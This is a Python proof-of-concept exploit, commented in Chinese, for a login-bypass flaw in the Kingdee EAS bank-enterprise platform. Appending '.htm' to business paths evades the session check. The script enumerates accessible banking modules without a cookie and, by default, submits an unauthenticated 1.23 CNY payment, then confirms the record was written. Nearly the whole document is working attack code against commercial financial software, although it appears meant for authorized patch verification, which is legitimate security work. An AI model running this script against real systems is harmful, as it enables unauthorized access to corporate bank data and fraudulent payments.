#!/usr/bin/env python3
"""金蝶 EAS 银企平台 · 后缀绕过登录校验 —— 复现脚本（补丁 PT182962 修复）

机制（ebservice_web.jar 反编译，银企平台 7.5 / PT176290）：
  LoginInterceptor.intercept()      末段含「.」且不以 .jsp 结尾 → 不查 session，直接放行
  DefaultDispatcher.processRequest() 路由前 uri.replaceAll("(?i)\\.htm$", "") 剥掉后缀再匹配 handler
  PermissionCheckInterceptor        只看 /manage/ 与 /detailinit/，/business/* 不管
  ⇒ 给任一业务路径加 .htm：登录检查看不见它，路由器却把它送回真实业务方法。

报告分三段：一、后缀矩阵  二、业务面  三、付款提交（含随机标记落库复核）→ 判定。
只打授权目标；付款默认只发一笔 1.23 CNY；全程不带 Cookie / Referer。
"""
import argparse, datetime, json, re, secrets, sys, unicodedata, urllib.error, urllib.parse, urllib.request


def pad(s, w):
    """按终端显示宽度补空格（中文/全角算 2 列）。"""
    s = str(s)
    dw = sum(2 if unicodedata.east_asian_width(c) in "WF" else 1 for c in s)
    return s + " " * max(0, w - dw)


def row(cells, widths):
    return "   " + "".join(pad(c, w) for c, w in zip(cells, widths)).rstrip()

MODULES = ["payment", "balance", "receipt", "query-pay", "detail", "hisBalance", "fixedbalance",
           "fixeddetail", "currentfixed", "margindetail", "marginbalance", "listAvailableBanks",
           "listLogins", "linkpayment", "query-linkpay"]
SUFFIXES = ["", ".htm", ".HTM", ".html", ".foo", ".jsp"]
MARKER = "银行前置机列表"   # listLogins 页面标题，用来确认拿到的是业务页而不是错误页


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def http(opener, method, url, form=None, timeout=15):
    data = urllib.parse.urlencode(form).encode() if form else None
    r = urllib.request.Request(url, data=data, method=method)
    r.add_header("User-Agent", "ebg-suffix-check/1.0")
    if form:
        r.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        resp = opener.open(r, timeout=timeout)
        return resp.status, resp.headers.get("Location", ""), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get("Location", ""), e.read().decode("utf-8", "replace")
    except Exception as e:                      # 连不上等：不是目标的结果
        return -1, "", str(e)


def hr(title):
    print("\n" + "─" * 74 + f"\n{title}\n" + "─" * 74)


def main():
    ap = argparse.ArgumentParser(description="金蝶 EAS 银企平台 后缀绕过登录校验 复现脚本")
    ap.add_argument("--target", required=True, help="http://host:5389")
    ap.add_argument("--payer-acc", default="6222000000000099", help="付款账号（需靶机已配置）")
    ap.add_argument("--payee-acc", default="6222000000000099")
    ap.add_argument("--amount", default="1.23")
    ap.add_argument("--no-pay", action="store_true", help="只做一、二段，不发付款请求")
    a = ap.parse_args()
    base = a.target.rstrip("/")
    op = urllib.request.build_opener(NoRedirect)
    tag = secrets.token_hex(6)

    print("═" * 74)
    print(" 金蝶 EAS 银企平台 · 后缀绕过登录校验        补丁 PT182962 修复")
    print("═" * 74)
    print(f" 目标        {base}")
    print(f" 时间        {datetime.datetime.now():%Y-%m-%d %H:%M:%S}")
    print(f" 会话        不带 Cookie、不带 Referer")
    print(f" 随机标记    {tag}")
    print(" 原理        LoginInterceptor：末段含「.」且非 .jsp 结尾 → 不查 session")
    print("             DefaultDispatcher：路由前 strip 掉 (?i)\\.htm$ → 对回真实 handler")
    print("             ⇒ 业务路径加 .htm：登录检查看不见，路由器却送回业务方法")

    # ───────── 一、后缀矩阵 ─────────
    hr("一、后缀矩阵   同一 handler，只改末段（无 Cookie  GET /business/listLogins<末段>）")
    print(row(["末段", "登录检查", "路由", "HTTP", "观察"], [10, 12, 10, 8, 0]))
    matrix = {}
    for s in SUFFIXES:
        st, loc, body = http(op, "GET", f"{base}/business/listLogins{s}")
        matrix[s] = (st, loc, body)
        if st == 302 and "/user/" in loc:
            check, route, note = "查", "—", "跳转 /user/，未登录被挡"
        elif st == 200:
            check, route = "跳过", "命中"
            note = f"{len(body)} B，拿到「{MARKER}」页" if MARKER in body else f"{len(body)} B（页面未含「{MARKER}」）"
        elif st == 404:
            check, route, note = "跳过", "未命中", "路由器只剥 .htm$，无映射 → 404"
        else:
            check, route, note = "?", "?", f"意外响应 {st}，{body[:60]!r}"
        print(row([s or "(无)", check, route, st, note], [10, 12, 10, 8, 0]))
    print("   读法：带点非 .jsp 的末段全部跳过了登录检查；其中只有 .htm（忽略大小写）能被路由回业务方法")
    ctrl_st, ctrl_loc, _ = matrix[""]
    htm_st, _, htm_body = matrix[".htm"]
    bypass = ctrl_st == 302 and "/user/" in ctrl_loc and htm_st == 200 and MARKER in htm_body

    # ───────── 二、业务面 ─────────
    hr("二、业务面   无 Cookie  GET /business/<模块>  对照组 = 同路径不加后缀")
    print(row(["模块", "不加后缀", ".htm", "页面大小"], [22, 16, 8, 0]))
    opened = 0
    for m in MODULES:
        st0, loc0, _ = http(op, "GET", f"{base}/business/{m}")
        st1, _, body1 = http(op, "GET", f"{base}/business/{m}.htm")
        c0 = f"{st0} → /user/" if st0 == 302 and "/user/" in loc0 else str(st0)
        if st1 == 200:
            opened += 1
        print(row([m, c0, st1, f"{len(body1)} B" if st1 == 200 else "-"], [22, 16, 8, 0]))
    print(f"   匿名可读的业务页：{opened}/{len(MODULES)}（不加后缀的对照组全部应被弹到 /user/）")

    # ───────── 三、付款提交 ─────────
    pay_result, pay_note, record_note = "未执行", "", ""
    if not a.no_pay:
        hr("三、付款提交   无 Cookie  POST，1.23 CNY，随机标记写入 desc 字段")
        q = f"{base}/business/query-pay/query.htm?page=1&pageSize=50"
        _, _, before = http(op, "GET", q)
        form = {
            "payerAccNo": a.payer_acc, "payeeAccNo": a.payee_acc, "payeeAccName": "VRX test",
            "payeeType": "company", "payeeCountry": "CN", "payeeProvince": "广东", "payeeCity": "深圳",
            "payeeBankName": "VRX测试银行", "payeeCnapsCode": "102100099996", "payeeBankAddr": "VRX",
            "payeeAreaCode": "0755", "amount": a.amount, "currency": "CNY", "feeType": "0",
            "subBizType": "pay", "use": "业务支付", "useCode": "-1", "desc": f"VRX-{tag}",
            "verifyField": "verifyField", "bookingDate": datetime.date.today().strftime("%Y%m%d"),
            "tokenKey": "1",
        }
        st0, loc0, body0 = http(op, "POST", f"{base}/business/payment", form)
        st1, _, body1 = http(op, "POST", f"{base}/business/payment.htm", form)
        print(row(["路径", "HTTP", "响应"], [28, 8, 0]))
        print(row(["/business/payment", st0, ("跳转 " + loc0 + "（未登录，未受理）") if st0 == 302 else repr(body0[:60])], [28, 8, 0]))
        print(row(["/business/payment.htm", st1, body1.strip()[:160]], [28, 8, 0]))
        try:
            j = json.loads(body1)
            status, msg = j.get("status"), j.get("statusMsg") or j.get("data") or ""
        except Exception:
            status, msg = None, body1[:160]
        _, _, after = http(op, "GET", q)
        record_note = ("落库复核：付款记录中找到本次随机标记" if tag in after and tag not in before
                       else "落库复核：付款记录中未找到本次随机标记")
        if st1 == 200 and status == "success":
            pay_result, pay_note = "已提交成功", f"后端返回「{msg}」；{record_note}"
        elif st1 == 200 and status == "error":
            where = ("停在许可检查（本靶机未导入 license）" if "许可" in msg else
                     "停在账号校验（本靶机未配置该付款账号）" if "账号" in msg else f"后端业务层返回：{msg}")
            pay_result, pay_note = "已到达后端业务层", f"穿过登录检查 → EBService.pay()，{where}；{record_note}"
        elif st1 == 302:
            pay_result, pay_note = "未复现", "带后缀的请求仍被弹到登录页"
        else:
            pay_result, pay_note = "未复现", f"HTTP {st1} {body1[:80]!r}"

    # ───────── 判定 ─────────
    hr("判定")
    print(f"   登录校验绕过        {'成立' if bypass else '不成立'}")
    print(f"   业务页面匿名可读    {opened}/{len(MODULES)}")
    if pay_note:
        print(f"   付款请求            {pay_result}")
        print(f"                      {pay_note}")
    print()
    return 0 if bypass else 1


if __name__ == "__main__":
    sys.exit(main())
